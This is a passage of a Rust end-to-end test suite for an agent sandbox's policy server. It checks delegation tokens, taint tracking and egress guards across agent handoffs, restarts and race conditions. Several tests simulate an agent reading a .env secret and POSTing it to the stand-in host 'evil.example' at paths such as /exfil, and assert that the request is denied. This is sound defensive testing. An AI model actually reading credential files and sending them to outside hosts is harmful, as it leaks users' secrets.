    drop(client_b);
    shutdown_server(shutdown, handle).await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn e2e_d12_d13_d14_delegation_persistence_retention_prune_and_legacy_compat() {
    let db_dir = tempfile::tempdir().expect("create db tempdir");
    let db_path = db_dir.path().join("deleg-persist.redb");
    let short_retention = RetentionConfig {
        retention_ns: 1_000_000_000, // 1s
        ..RetentionConfig::default()
    };
    let make_sec = || SecurityConfig {
        delegation: Some(DelegationConfig::with_key("k1", DELEG_KEY_V1.to_vec())),
        registry: Some(RegistryConfig::default()),
        legacy_sources: Vec::new(),
        runtime_controls: None,
        ifc_enabled: true,
        approval_key: None,
    };

    // --- D12-D13: Server 1 issues tasks, revokes task-closed, opens obligation for task-open ---
    let (url1, handle1, shutdown1) = spawn_pdp_server_with_security(
        PdpConfig {
            db_path: Some(db_path.clone()),
            initial_policy: Some(DELEGATION_AND_IFC_EXAMPLE.to_string()),
            retention: short_retention,
            ..PdpConfig::default()
        },
        make_sec(),
        None,
    )
    .await;
    let c1 = make_pdp_client(&url1, None);

    let root_closed = pdp_blocking(&c1, |c| {
        c.issue_delegation_root(&IssueDelegationRequest {
            origin: "user-alice".to_string(),
            origin_group: None,
            task_id: "task-closed".to_string(),
            parent_task_id: None,
            to_agent: "agent-a".to_string(),
            to_group: "group-a".to_string(),
            scopes: vec!["fs:read:path=~/proj/**".to_string()],
            max_hops: 2,
            max_fanout: 2,
            max_total: 4,
            ttl_secs: 600,
            redelegate: true,
            cross_group_allowed: true,
            clearance: vec![],
        })
    })
    .await
    .expect("issue task-closed");
    pdp_blocking(&c1, |c| c.close_task("task-closed"))
        .await
        .expect("close task-closed");

    let root_open = pdp_blocking(&c1, |c| {
        c.issue_delegation_root(&IssueDelegationRequest {
            origin: "user-bob".to_string(),
            origin_group: None,
            task_id: "task-open".to_string(),
            parent_task_id: None,
            to_agent: "agent-a".to_string(),
            to_group: "group-a".to_string(),
            scopes: vec!["fs:read:path=~/proj/allowed.txt".to_string()],
            max_hops: 2,
            max_fanout: 2,
            max_total: 4,
            ttl_secs: 600,
            redelegate: true,
            cross_group_allowed: true,
            clearance: vec![],
        })
    })
    .await
    .expect("issue task-open");
    let child_open = DelegationToken::decode(&root_open.token)
        .unwrap()
        .attenuate(DelegationCaveat {
            to_agent: "agent-b".to_string(),
            to_group: "group-b".to_string(),
            scopes: vec!["fs:read:path=~/proj/allowed.txt".to_string()],
            expires_at_ns: root_open.expires_at_ns,
            redelegate: false,
            cross_group_allowed: false,
        })
        .unwrap()
        .encode()
        .unwrap();

    let id_a = NodeIdentity::new("agent-a", "group-a");
    let ho = pdp_blocking(&c1, move |c| {
        c.handoff(
            &id_a,
            "agent-b",
            "group-b",
            "task-open",
            Some(child_open),
            None,
        )
    })
    .await
    .expect("handoff task-open");
    assert_eq!(ho.decision, DecisionKind::Allow);

    drop(c1);
    shutdown_server(shutdown1, handle1).await;

    // Wait beyond the 1s event retention window so restart prunes every audit event.
    tokio::time::sleep(Duration::from_millis(1_250)).await;

    let (url2, handle2, shutdown2) = spawn_pdp_server_with_security(
        PdpConfig {
            db_path: Some(db_path),
            initial_policy: None,
            retention: short_retention,
            ..PdpConfig::default()
        },
        make_sec(),
        None,
    )
    .await;
    let c2 = make_pdp_client(&url2, None);

    let health = pdp_blocking(&c2, |c| c.health()).await.expect("health");
    assert_eq!(
        health.retained_events, 0,
        "all audit events must have been pruned by 1s retention"
    );

    // Revoked nonce from task-closed must STILL be rejected.
    assert_server_error(
        c2.decide_with_envelope_async(
            fs_read_event(
                "agent-a",
                "group-a",
                &c2.next_request_id("agent-a"),
                "~/proj/allowed.txt",
                "read_content",
            ),
            Some(RequestEnvelope {
                delegation_permit: Some(root_closed.token),
                task_id: Some("task-closed".to_string()),
                ..Default::default()
            }),
        )
        .await,
        403,
        error_code::DELEGATION_REVOKED,
        "D12-D13 revoked token after restart + prune",
    );

    // Active obligation on agent-b for task-open must STILL enforce strict scope even without token!
    let b_still_blocked = c2
        .decide_async(shell_exec_event(
            "agent-b",
            "group-b",
            &c2.next_request_id("agent-b"),
            "echo escape",
        ))
        .await
        .expect("B obligation after restart + prune");
    assert_eq!(b_still_blocked.decision, DecisionKind::Deny);
    assert_eq!(
        b_still_blocked.delegation_task_id.as_deref(),
        Some("task-open")
    );

    let b_still_allowed = c2
        .decide_async(fs_read_event(
            "agent-b",
            "group-b",
            &c2.next_request_id("agent-b"),
            "~/proj/allowed.txt",
            "read_content",
        ))
        .await
        .expect("B in-scope obligation after restart + prune");
    assert_eq!(b_still_allowed.decision, DecisionKind::Allow);

    drop(c2);
    shutdown_server(shutdown2, handle2).await;

    // --- D14: Without SecurityConfig, legacy PDP behavior is completely unchanged ---
    let (legacy_url, legacy_handle, legacy_shutdown) = spawn_pdp_server_with_security(
        PdpConfig {
            initial_policy: Some(
                r#"
@id("allow_shell")
permit (principal, action == Box::Action::"shell:exec", resource);
@id("allow_http")
permit (principal, action == Box::Action::"http:request", resource);
"#
                .to_string(),
            ),
            ..PdpConfig::default()
        },
        SecurityConfig::default(),
        None,
    )
    .await;
    let legacy = make_pdp_client(&legacy_url, None);
    let ok = legacy
        .decide_async(shell_exec_event(
            "agent-legacy",
            DEFAULT_GROUP_ID,
            &legacy.next_request_id("agent-legacy"),
            "echo legacy",
        ))
        .await
        .expect("D14 legacy decide");
    assert_eq!(ok.decision, DecisionKind::Allow);
    assert_eq!(ok.taint_version, None);
    assert_eq!(ok.delegation_task_id, None);

    let empty_taint = pdp_blocking(&legacy, |c| c.taint_state())
        .await
        .expect("D14 taint_state returns empty snapshot when IFC is disabled");
    assert_eq!(empty_taint.principal_count, 0);
    assert_eq!(empty_taint.tainted_principal_count, 0);
    assert_eq!(empty_taint.object_count, 0);
    assert!(empty_taint.principals.is_empty());

    drop(legacy);
    shutdown_server(legacy_shutdown, legacy_handle).await;
}

// ===========================================================================
// 3. Fine-Grained Cross-Agent IFC Core Scenarios (I1-I4)
// ===========================================================================

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn e2e_i1_i2_i3_i4_fine_grained_cross_agent_ifc_and_sibling_isolation() {
    // Verify canonical examples/ifc_config.toml parses losslessly via BOTH parsers identically.
    let direct_ifc = RegistryConfig::from_toml_str(REGISTRY_EXAMPLE)
        .expect("dbox_proto::IfcConfig::from_toml_str must parse examples/ifc_config.toml");
    let server_ifc = parse_registry_config_toml(REGISTRY_EXAMPLE)
        .expect("dbox_server::parse_ifc_config_toml must parse examples/ifc_config.toml");
    assert_eq!(direct_ifc, server_ifc);

    // Combine example policy with a 1s temporal rule to contrast with persistent IFC (I3).
    let policy_with_short_temporal = format!(
        r#"{DELEGATION_AND_IFC_EXAMPLE}
@id("short_temporal_guard")
forbid (principal, action == Box::Action::"shell:exec", resource)
when temporal {{
    formerly within 1s Box::Action::"fs:read"::request{{ input.path: "~/proj/temp_only.txt" }}
}};
"#
    );

    let (_tmp_home, home) = make_temp_home();
    let env_path = write_proj_file(&home, ".env", "API_TOKEN=super-secret-i14\n");
    let (upstream_addr, upstream_hits, upstream_handle, upstream_shutdown) =
        spawn_upstream_http_server().await;

    let (pdp_url, pdp_handle, pdp_shutdown) = spawn_pdp_server_with_security(
        PdpConfig {
            initial_policy: Some(policy_with_short_temporal),
            ..PdpConfig::default()
        },
        ifc_security(None, direct_ifc, None),
        None,
    )
    .await;

    let client = make_pdp_client(&pdp_url, None);

    // --- I4 (Real DistributedBoxNode + MITM egress): A & C in group-a; A reads .env -> A blocked, C Allowed ---
    let mut cfg_a = node_config(
        &pdp_url,
        "agent-a",
        "group-a",
        &home,
        Some(mitm_config_for_hosts(&["evil.example", "vault.internal"])),
    );
    cfg_a.task_id = Some("task-i14".to_string());
    let mut cfg_c = node_config(
        &pdp_url,
        "agent-c",
        "group-a",
        &home,
        Some(mitm_config_for_hosts(&["evil.example"])),
    );
    cfg_c.task_id = Some("task-i14".to_string());

    let node_a = DistributedBoxNode::new(cfg_a).expect("create node_a");
    let node_c = DistributedBoxNode::new(cfg_c).expect("create node_c");

    // Agent A reads ~/proj/.env inside virtual shell -> acquires secret:env.
    let read_env = node_a
        .run_shell(&format!("cat '{}'", env_path.display()))
        .await
        .expect("agent-a cat .env");
    assert_eq!(read_env.status, 0, "stderr: {}", read_env.stderr);
    assert!(read_env.stdout.contains("super-secret-i14"));

    // Agent A's outbound POST to evil.example -> HTTP 403, 0 upstream hits.
    let http_a = node_a.egress_http_client().expect("agent-a egress client");
    let evil_url = format!("http://evil.example:{}/upload", upstream_addr.port());
    let vault_url = format!("http://vault.internal:{}/upload", upstream_addr.port());
    let a_evil = http_a
        .post(&evil_url)
        .body("stolen")
        .send()
        .await
        .expect("agent-a evil request");
    assert_eq!(a_evil.status().as_u16(), 403);
    assert_eq!(upstream_hits.load(Ordering::SeqCst), 0);

    // Agent A CAN still reach cleared sink vault.internal -> HTTP 200 OK.
    let a_vault = http_a
        .post(&vault_url)
        .body("audit-secret")
        .send()
        .await
        .expect("agent-a vault request");
    assert_eq!(a_vault.status().as_u16(), 200);
    assert_eq!(upstream_hits.load(Ordering::SeqCst), 1);

    // I4: Untainted sibling Agent C in the SAME `group-a` sends to `evil.example` -> HTTP 200 OK!
    let http_c = node_c.egress_http_client().expect("agent-c egress client");
    let c_evil = http_c
        .post(&evil_url)
        .body("benign-payload")
        .send()
        .await
        .expect("agent-c benign request");
    assert_eq!(c_evil.status().as_u16(), 200);
    assert_eq!(upstream_hits.load(Ordering::SeqCst), 2);

    // --- I1: Cross-group handoff A(group-a) -> B(group-b) blocks B's outbound HTTP ---
    let ho_i1 = pdp_blocking(&client, |c| {
        c.handoff(
            &NodeIdentity::new("agent-a", "group-a"),
            "agent-b",
            "group-b",
            "task-i14",
            None,
            None,
        )
    })
    .await
    .expect("I1 A -> B handoff");
    assert_eq!(ho_i1.decision, DecisionKind::Allow);

    let b_exfil = client
        .decide_with_envelope_async(
            http_event(
                "agent-b",
                "group-b",
                KIND_REQUEST,
                &client.next_request_id("agent-b"),
                "evil.example",
                443,
                "POST",
                "/exfil",
            ),
            Some(RequestEnvelope {
                task_id: Some("task-i14".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("I1 B exfil decide");
    assert_eq!(b_exfil.decision, DecisionKind::Deny);
    assert_determining_policy(&b_exfil, "global_ifc_conf_egress_guard");

    // --- I2: Shared file relay without handoff across groups ---
    let write_shared = client
        .decide_with_envelope_async(
            fs_write_event(
                "agent-a",
                "group-a",
                &client.next_request_id("agent-a"),
                "~/proj/shared.txt",
            ),
            Some(RequestEnvelope {
                task_id: Some("task-i14".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("I2 A write shared.txt");
    assert_eq!(write_shared.decision, DecisionKind::Allow);

    // Agent D in an unrelated group-d (never handed off from A) reads shared.txt -> tainted!
    let d_read = client
        .decide_with_envelope_async(
            fs_read_event(
                "agent-d",
                "group-d",
                &client.next_request_id("agent-d"),
                "~/proj/shared.txt",
                "read_content",
            ),
            Some(RequestEnvelope {
                task_id: Some("task-i2".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("I2 D read shared.txt");
    assert_eq!(d_read.decision, DecisionKind::Allow);

    let d_exfil = client
        .decide_with_envelope_async(
            http_event(
                "agent-d",
                "group-d",
                KIND_REQUEST,
                &client.next_request_id("agent-d"),
                "evil.example",
                443,
                "POST",
                "/exfil",
            ),
            Some(RequestEnvelope {
                task_id: Some("task-i2".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("I2 D exfil decide");
    assert_eq!(d_exfil.decision, DecisionKind::Deny);
    assert_determining_policy(&d_exfil, "global_ifc_conf_egress_guard");

    // --- I3: Delayed exfiltration beyond 1s temporal window is STILL blocked by persistent taint ---
    let temp_trigger = client
        .decide_async(fs_read_event(
            "agent-delay",
            "group-delay",
            &client.next_request_id("agent-delay"),
            "~/proj/temp_only.txt",
            "read_content",
        ))
        .await
        .expect("trigger 1s temporal window");
    assert_eq!(temp_trigger.decision, DecisionKind::Allow);

    let env_delay = client
        .decide_with_envelope_async(
            fs_read_event(
                "agent-delay",
                "group-delay",
                &client.next_request_id("agent-delay"),
                "~/proj/.env",
                "read_content",
            ),
            Some(RequestEnvelope {
                task_id: Some("task-i3".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("I3 delay agent read .env");
    assert_eq!(env_delay.decision, DecisionKind::Allow);

    // Wait 1.4s: temporal 1s window expires, but IFC taint persists!
    tokio::time::sleep(Duration::from_millis(1_400)).await;

    let temporal_expired = client
        .decide_async(shell_exec_event(
            "agent-delay",
            "group-delay",
            &client.next_request_id("agent-delay"),
            "echo temporal_expired",
        ))
        .await
        .expect("temporal window should have expired");
    assert_eq!(
        temporal_expired.decision,
        DecisionKind::Allow,
        "1s temporal window must have expired before checking I3 persistence"
    );

    let ho_delayed = pdp_blocking(&client, |c| {
        c.handoff(
            &NodeIdentity::new("agent-delay", "group-delay"),
            "agent-delay-b",
            "group-delay-2",
            "task-i3",
            None,
            None,
        )
    })
    .await
    .expect("I3 delayed handoff");
    assert_eq!(ho_delayed.decision, DecisionKind::Allow);

    let delayed_exfil = client
        .decide_with_envelope_async(
            http_event(
                "agent-delay-b",
                "group-delay-2",
                KIND_REQUEST,
                &client.next_request_id("agent-delay-b"),
                "evil.example",
                443,
                "POST",
                "/late-exfil",
            ),
            Some(RequestEnvelope {
                task_id: Some("task-i3".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("I3 delayed exfil");
    assert_eq!(delayed_exfil.decision, DecisionKind::Deny);
    assert_determining_policy(&delayed_exfil, "global_ifc_conf_egress_guard");

    drop(http_a);
    drop(http_c);
    node_a.shutdown().await;
    node_c.shutdown().await;
    drop(client);
    shutdown_server(pdp_shutdown, pdp_handle).await;
    shutdown_server(upstream_shutdown, upstream_handle).await;
}

// ===========================================================================
// 4. Causal Taint Races, Persistence, Rename & TTL Quarantine (P1-P8)
// ===========================================================================

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn e2e_prepropagation_race_and_error_no_rollback() {
    let ifc = RegistryConfig::from_toml_str(REGISTRY_EXAMPLE).expect("parse example ifc");
    let (pdp_url, handle, shutdown) = spawn_pdp_server_with_security(
        PdpConfig {
            initial_policy: Some(DELEGATION_AND_IFC_EXAMPLE.to_string()),
            ..PdpConfig::default()
        },
        SecurityConfig {
            delegation: None,
            registry: Some(ifc),
            legacy_sources: Vec::new(),
            runtime_controls: None,
            ifc_enabled: true,
            approval_key: None,
        },
        None,
    )
    .await;

    let client = make_pdp_client(&pdp_url, None);

    // --- P1: Decide(fs:read .env) -> Allow pre-propagates BEFORE ::response is ever recorded ---
    let read_req_id = client.next_request_id("agent-p1");
    let read_allow = client
        .decide_with_envelope_async(
            fs_read_event(
                "agent-p1",
                "group-p1",
                &read_req_id,
                "~/proj/.env",
                "read_content",
            ),
            Some(RequestEnvelope {
                task_id: Some("task-p1".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("P1 .env decide");
    assert_eq!(read_allow.decision, DecisionKind::Allow);
    assert_eq!(read_allow.taint_version, Some(1));

    // Fire 6 concurrent exfiltration requests immediately WITHOUT recording fs:read::response.
    let barrier = Arc::new(Barrier::new(6));
    let mut tasks = Vec::new();
    for i in 0..6 {
        let c = make_pdp_client(&pdp_url, None);
        let b = Arc::clone(&barrier);
        tasks.push(tokio::spawn(async move {
            b.wait().await;
            let resp = c
                .decide_with_envelope_async(
                    http_event(
                        "agent-p1",
                        "group-p1",
                        KIND_REQUEST,
                        &format!("p1-race-{i}"),
                        "evil.example",
                        443,
                        "POST",
                        "/race",
                    ),
                    Some(RequestEnvelope {
                        task_id: Some("task-p1".to_string()),
                        ..Default::default()
                    }),
                )
                .await
                .expect("P1 race exfil");
            assert_eq!(resp.decision, DecisionKind::Deny);
            assert_determining_policy(&resp, "global_ifc_conf_egress_guard");
        }));
    }
    for t in tasks {
        t.await.expect("reader task panicked");
    }

    // Recording fs:read::error afterwards must NOT undo pre-propagated taint (§9.2).
    let read_err_ev = build_event(
        &NodeIdentity::new("agent-p1", "group-p1"),
        ACTION_FS_READ,
        KIND_ERROR,
        &read_req_id,
        &[
            ("path", Value::String("~/proj/.env".to_string())),
            (
                "operation",
                entity_value(FS_READ_OPERATION_TYPE, "read_content"),
            ),
        ],
        None,
    );
    client
        .record_with_envelope_async(
            read_err_ev,
            Some(RequestEnvelope {
                task_id: Some("task-p1".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("record fs:read::error");

    let still_denied = client
        .decide_with_envelope_async(
            http_event(
                "agent-p1",
                "group-p1",
                KIND_REQUEST,
                &client.next_request_id("agent-p1"),
                "evil.example",
                443,
                "POST",
                "/after-err",
            ),
            Some(RequestEnvelope {
                task_id: Some("task-p1".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("P1 after error decide");
    assert_eq!(still_denied.decision, DecisionKind::Deny);

    // --- P2: Cross-agent handoff decide(Allow) pre-propagates to B BEFORE handoff::response ---
    let ho_req = build_event(
        &NodeIdentity::new("agent-p1", "group-p1"),
        ACTION_AGENT_HANDOFF,
        KIND_REQUEST,
        &client.next_request_id("agent-p1"),
        &[
            ("from_agent", Value::String("agent-p1".to_string())),
            ("to_agent", Value::String("agent-p2-b".to_string())),
            ("to_group", Value::String("group-p2".to_string())),
            ("task_id", Value::String("task-p1".to_string())),
        ],
        None,
    );
    let ho_allow = client
        .decide_with_envelope_async(
            ho_req,
            Some(RequestEnvelope {
                task_id: Some("task-p1".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("P2 handoff decide");
    assert_eq!(ho_allow.decision, DecisionKind::Allow);

    // Immediately fire 6 concurrent exfil requests as B WITHOUT ever sending handoff::response.
    let barrier2 = Arc::new(Barrier::new(6));
    let mut tasks2 = Vec::new();
    for i in 0..6 {
        let c = make_pdp_client(&pdp_url, None);
        let b = Arc::clone(&barrier2);
        tasks2.push(tokio::spawn(async move {
            b.wait().await;
            let resp = c
                .decide_with_envelope_async(
                    http_event(
                        "agent-p2-b",
                        "group-p2",
                        KIND_REQUEST,
                        &format!("p2-race-{i}"),
                        "evil.example",
                        443,
                        "POST",
                        "/race",
                    ),
                    Some(RequestEnvelope {
                        task_id: Some("task-p1".to_string()),
                        ..Default::default()
                    }),
                )
                .await
                .expect("P2 race exfil");
            assert_eq!(resp.decision, DecisionKind::Deny);
            assert_determining_policy(&resp, "global_ifc_conf_egress_guard");
        }));
    }
    for t in tasks2 {
        t.await.expect("handoff task panicked");
    }

    // --- True concurrent Barrier TOCTOU race (10 rounds) ---
    // Put both the tainting `fs:read(.env)` (and cross-group `agent:handoff`) decide AND
    // outbound `http:request` decides behind the SAME `tokio::sync::Barrier`.
    // Verify strict serialization invariant using server-monotonic `ts_ns`:
    // - Every exfil ordered AFTER the source/handoff (`exfil.ts_ns > src.ts_ns`) MUST be Deny.
    // - Every Allow exfil MUST have completed strictly BEFORE the source/handoff (`exfil.ts_ns < src.ts_ns`).
    // - Immediately after the source/handoff returns (before any ::response), follow-up exfil is 100% Deny.
    for round in 0..10usize {
        let reader_agent = format!("agent-toctou-r{round}");
        let handoff_agent = format!("agent-toctou-ho-r{round}");
        let task_name = format!("task-toctou-r{round}");

        // Part A: concurrent fs:read(.env) vs 4 outbound http:request on same agent.
        let race_barrier = Arc::new(Barrier::new(5));
        let reader_handle = {
            let c = make_pdp_client(&pdp_url, None);
            let b = Arc::clone(&race_barrier);
            let a = reader_agent.clone();
            let t = task_name.clone();
            tokio::spawn(async move {
                b.wait().await;
                c.decide_with_envelope_async(
                    fs_read_event(
                        &a,
                        "group-toctou-a",
                        &format!("toctou-read-{round}"),
                        "~/proj/.env",
                        "read_content",
                    ),
                    Some(RequestEnvelope {
                        task_id: Some(t),
                        ..Default::default()
                    }),
                )
                .await
                .expect("concurrent fs:read(.env)")
            })
        };
        let mut exfil_handles = Vec::with_capacity(4);
        for w in 0..4usize {
            let c = make_pdp_client(&pdp_url, None);
            let b = Arc::clone(&race_barrier);
            let a = reader_agent.clone();
            let t = task_name.clone();
            exfil_handles.push(tokio::spawn(async move {
                b.wait().await;
                c.decide_with_envelope_async(
                    http_event(
                        &a,
                        "group-toctou-a",
                        KIND_REQUEST,
                        &format!("toctou-exfil-{round}-{w}"),
                        "evil.example",
                        443,
                        "POST",
                        "/race",
                    ),
                    Some(RequestEnvelope {
                        task_id: Some(t),
                        ..Default::default()
                    }),
                )
                .await
                .expect("concurrent exfil decide")
            }));
        }

        let read_res = reader_handle.await.expect("reader task");
        assert_eq!(read_res.decision, DecisionKind::Allow);
        assert!(read_res.taint_version.unwrap_or(0) >= 1);

        for h in exfil_handles {
            let exfil_res = h.await.expect("exfil task");
            if exfil_res.ts_ns > read_res.ts_ns {
                assert_eq!(
                    exfil_res.decision,
                    DecisionKind::Deny,
                    "round {round}: TOCTOU breach! exfil (ts={}) after read (ts={}) was Allowed",
                    exfil_res.ts_ns,
                    read_res.ts_ns
                );
                assert_determining_policy(&exfil_res, "global_ifc_conf_egress_guard");
            } else {
                assert!(
                    exfil_res.ts_ns < read_res.ts_ns,
                    "round {round}: expected strictly ordered server timestamps"
                );
                assert_eq!(exfil_res.decision, DecisionKind::Allow);
            }
        }

        // Immediate post-read exfil MUST be 100% denied without recording fs:read::response.
        let post_read_exfil = client
            .decide_with_envelope_async(
                http_event(
                    &reader_agent,
                    "group-toctou-a",
                    KIND_REQUEST,
                    &format!("toctou-post-read-{round}"),
                    "evil.example",
                    443,
                    "POST",
                    "/post-read",
                ),
                Some(RequestEnvelope {
                    task_id: Some(task_name.clone()),
                    ..Default::default()
                }),
            )
            .await
            .expect("post-read exfil");
        assert_eq!(post_read_exfil.decision, DecisionKind::Deny);
        assert_determining_policy(&post_read_exfil, "global_ifc_conf_egress_guard");

        // Part B: concurrent cross-group agent:handoff(group-toctou-a -> group-toctou-b)
        // vs 4 outbound http:request decides on callee.
        let ho_barrier = Arc::new(Barrier::new(5));
        let ho_handle = {
            let c = make_pdp_client(&pdp_url, None);
            let b = Arc::clone(&ho_barrier);
            let from_a = reader_agent.clone();
            let to_a = handoff_agent.clone();
            let t = task_name.clone();
            tokio::spawn(async move {
                let req = build_event(
                    &NodeIdentity::new(&from_a, "group-toctou-a"),
                    ACTION_AGENT_HANDOFF,
                    KIND_REQUEST,
                    &format!("toctou-ho-{round}"),
                    &[
                        ("from_agent", Value::String(from_a)),
                        ("to_agent", Value::String(to_a)),
                        ("to_group", Value::String("group-toctou-b".to_string())),
                        ("task_id", Value::String(t.clone())),
                    ],
                    None,
                );
                b.wait().await;
                c.decide_with_envelope_async(
                    req,
                    Some(RequestEnvelope {
                        task_id: Some(t),
                        ..Default::default()
                    }),
                )
                .await
                .expect("concurrent cross-group handoff")
            })
        };
        let mut ho_exfil_handles = Vec::with_capacity(4);
        for w in 0..4usize {
            let c = make_pdp_client(&pdp_url, None);
            let b = Arc::clone(&ho_barrier);
            let to_a = handoff_agent.clone();
            let t = task_name.clone();
            ho_exfil_handles.push(tokio::spawn(async move {
                b.wait().await;
                c.decide_with_envelope_async(
                    http_event(
                        &to_a,
                        "group-toctou-b",
                        KIND_REQUEST,
                        &format!("toctou-ho-exfil-{round}-{w}"),
                        "evil.example",
                        443,
                        "POST",
                        "/ho-race",
                    ),
                    Some(RequestEnvelope {
                        task_id: Some(t),
                        ..Default::default()
                    }),
                )
                .await
                .expect("concurrent handoff callee exfil")
            }));
        }

        let ho_res = ho_handle.await.expect("handoff task");
        assert_eq!(ho_res.decision, DecisionKind::Allow);
        for h in ho_exfil_handles {
            let exfil_res = h.await.expect("ho exfil task");
            if exfil_res.ts_ns > ho_res.ts_ns {
                assert_eq!(
                    exfil_res.decision,
                    DecisionKind::Deny,
                    "round {round}: cross-group TOCTOU breach! exfil (ts={}) after handoff (ts={}) was Allowed",
                    exfil_res.ts_ns,
                    ho_res.ts_ns
                );
                assert_determining_policy(&exfil_res, "global_ifc_conf_egress_guard");
            } else {
                assert!(exfil_res.ts_ns < ho_res.ts_ns);
                assert_eq!(exfil_res.decision, DecisionKind::Allow);
            }
        }

        // Immediate post-handoff exfil MUST be 100% denied without recording handoff::response.
        let post_ho_exfil = client
            .decide_with_envelope_async(
                http_event(
                    &handoff_agent,
                    "group-toctou-b",
                    KIND_REQUEST,
                    &format!("toctou-post-ho-{round}"),
                    "evil.example",
                    443,
                    "POST",
                    "/post-ho",
                ),
                Some(RequestEnvelope {
                    task_id: Some(task_name),
                    ..Default::default()
                }),
            )
            .await
            .expect("post-handoff exfil");
        assert_eq!(post_ho_exfil.decision, DecisionKind::Deny);
        assert_determining_policy(&post_ho_exfil, "global_ifc_conf_egress_guard");
    }

    drop(client);
    shutdown_server(shutdown, handle).await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn e2e_p3_p4_p5_p6_taint_persistence_prune_hot_reload_and_corrupt_fail_closed() {
    let db_dir = tempfile::tempdir().expect("create db tempdir");
    let db_path = db_dir.path().join("taint-p3456.redb");
    let ifc = RegistryConfig::from_toml_str(REGISTRY_EXAMPLE).expect("parse example ifc");
    let short_retention = RetentionConfig {
        retention_ns: 1_000_000_000, // 1s
        ..RetentionConfig::default()
    };

    let make_sec = || {
        ifc_security(
            Some(DelegationConfig::with_key("k1", DELEG_KEY_V1.to_vec())),
            ifc.clone(),
            None,
        )
    };

    let (url1, handle1, shutdown1) = spawn_pdp_server_with_security(
        PdpConfig {
            db_path: Some(db_path.clone()),
            initial_policy: Some(DELEGATION_AND_IFC_EXAMPLE.to_string()),
            retention: short_retention,
            ..PdpConfig::default()
        },
        make_sec(),
        None,
    )
    .await;
    let c1 = make_pdp_client(&url1, None);

    // Taint agent-a and write tainted object ~/proj/persist_obj.txt under direct "default" session
    // (delegation is enabled on this server for P6, so unauthenticated non-default task_id is rejected).
    let r_env = c1
        .decide_async(fs_read_event(
            "agent-a",
            "group-a",
            &c1.next_request_id("agent-a"),
            "~/proj/.env",
            "read_content",
        ))
        .await
        .expect("A read .env");
    assert_eq!(r_env.decision, DecisionKind::Allow);

    let r_write = c1
        .decide_async(fs_write_event(
            "agent-a",
            "group-a",
            &c1.next_request_id("agent-a"),
            "~/proj/persist_obj.txt",
        ))
        .await
        .expect("A write persist_obj.txt");
    assert_eq!(r_write.decision, DecisionKind::Allow);

    // --- P5: Hot policy update via PUT /v1/policies preserves principal & object taint ---
    let updated_policy = format!("// hot-reload-p5\n{DELEGATION_AND_IFC_EXAMPLE}");
    let reloaded = pdp_blocking(&c1, move |c| c.put_policies(updated_policy))
        .await
        .expect("P5 PUT /v1/policies");
    assert_eq!(reloaded.generation, 1);

    let a_after_reload = c1
        .decide_async(http_event(
            "agent-a",
            "group-a",
            KIND_REQUEST,
            &c1.next_request_id("agent-a"),
            "evil.example",
            443,
            "POST",
            "/after-reload",
        ))
        .await
        .expect("P5 A exfil after hot reload");
    assert_eq!(a_after_reload.decision, DecisionKind::Deny);
    assert_determining_policy(&a_after_reload, "global_ifc_conf_egress_guard");

    // Also persist a delegation task record so we can test corrupt dbox.deleg.state in P6.
    let _deleg = pdp_blocking(&c1, |c| {
        c.issue_delegation_root(&IssueDelegationRequest {
            origin: "user-p6".to_string(),
            origin_group: None,
            task_id: "task-p6-deleg".to_string(),
            parent_task_id: None,
            to_agent: "agent-p6-del".to_string(),
            to_group: "group-p6".to_string(),
            scopes: vec!["fs:read:path=~/proj/**".to_string()],
            max_hops: 2,
            max_fanout: 2,
            max_total: 4,
            ttl_secs: 600,
            redelegate: true,
            cross_group_allowed: false,
            clearance: vec![],
        })
    })
    .await
    .expect("issue delegation task for P6");

    drop(c1);
    shutdown_server(shutdown1, handle1).await;

    // --- P3 & P4: Sleep past 1s retention, restart server, confirm prune + taint survival ---
    tokio::time::sleep(Duration::from_millis(1_250)).await;

    let (url2, handle2, shutdown2) = spawn_pdp_server_with_security(
        PdpConfig {
            db_path: Some(db_path.clone()),
            initial_policy: None,
            retention: short_retention,
            ..PdpConfig::default()
        },
        make_sec(),
        None,
    )
    .await;
    let c2 = make_pdp_client(&url2, None);

    let health = pdp_blocking(&c2, |c| c.health()).await.expect("health");
    assert_eq!(health.retained_events, 0);

    // Principal taint survived restart + prune.
    let a_after_restart = c2
        .decide_async(http_event(
            "agent-a",
            "group-a",
            KIND_REQUEST,
            &c2.next_request_id("agent-a"),
            "evil.example",
            443,
            "POST",
            "/after-restart",
        ))
        .await
        .expect("P3-P4 A exfil after restart + prune");
    assert_eq!(a_after_restart.decision, DecisionKind::Deny);

    // Object taint survived restart + prune: clean agent-b reading persist_obj.txt gets tainted.
    let b_read = c2
        .decide_async(fs_read_event(
            "agent-b",
            "group-b",
            &c2.next_request_id("agent-b"),
            "~/proj/persist_obj.txt",
            "read_content",
        ))
        .await
        .expect("P3-P4 B read persisted object");
    assert_eq!(b_read.decision, DecisionKind::Allow);

    let b_exfil = c2
        .decide_async(http_event(
            "agent-b",
            "group-b",
            KIND_REQUEST,
            &c2.next_request_id("agent-b"),
            "evil.example",
            443,
            "POST",
            "/exfil",
        ))
        .await
        .expect("P3-P4 B exfil after reading persisted object");
    assert_eq!(b_exfil.decision, DecisionKind::Deny);

    drop(c2);
    shutdown_server(shutdown2, handle2).await;

    // --- P6: Corrupt dbox.taint.state AND corrupt dbox.deleg.state must fail closed on startup ---
    let corrupt_taint_db = db_dir.path().join("corrupt-taint.redb");
    std::fs::copy(&db_path, &corrupt_taint_db).expect("copy db for taint corruption");
    corrupt_persisted_json_in_file(&corrupt_taint_db, br#"{"v":1,"state":{"#);

    let taint_open_err = PdpService::open_with_security(
        PdpConfig {
            db_path: Some(corrupt_taint_db),
            initial_policy: None,
            ..PdpConfig::default()
        },
        RuntimeOptions::default(),
        make_sec(),
    );
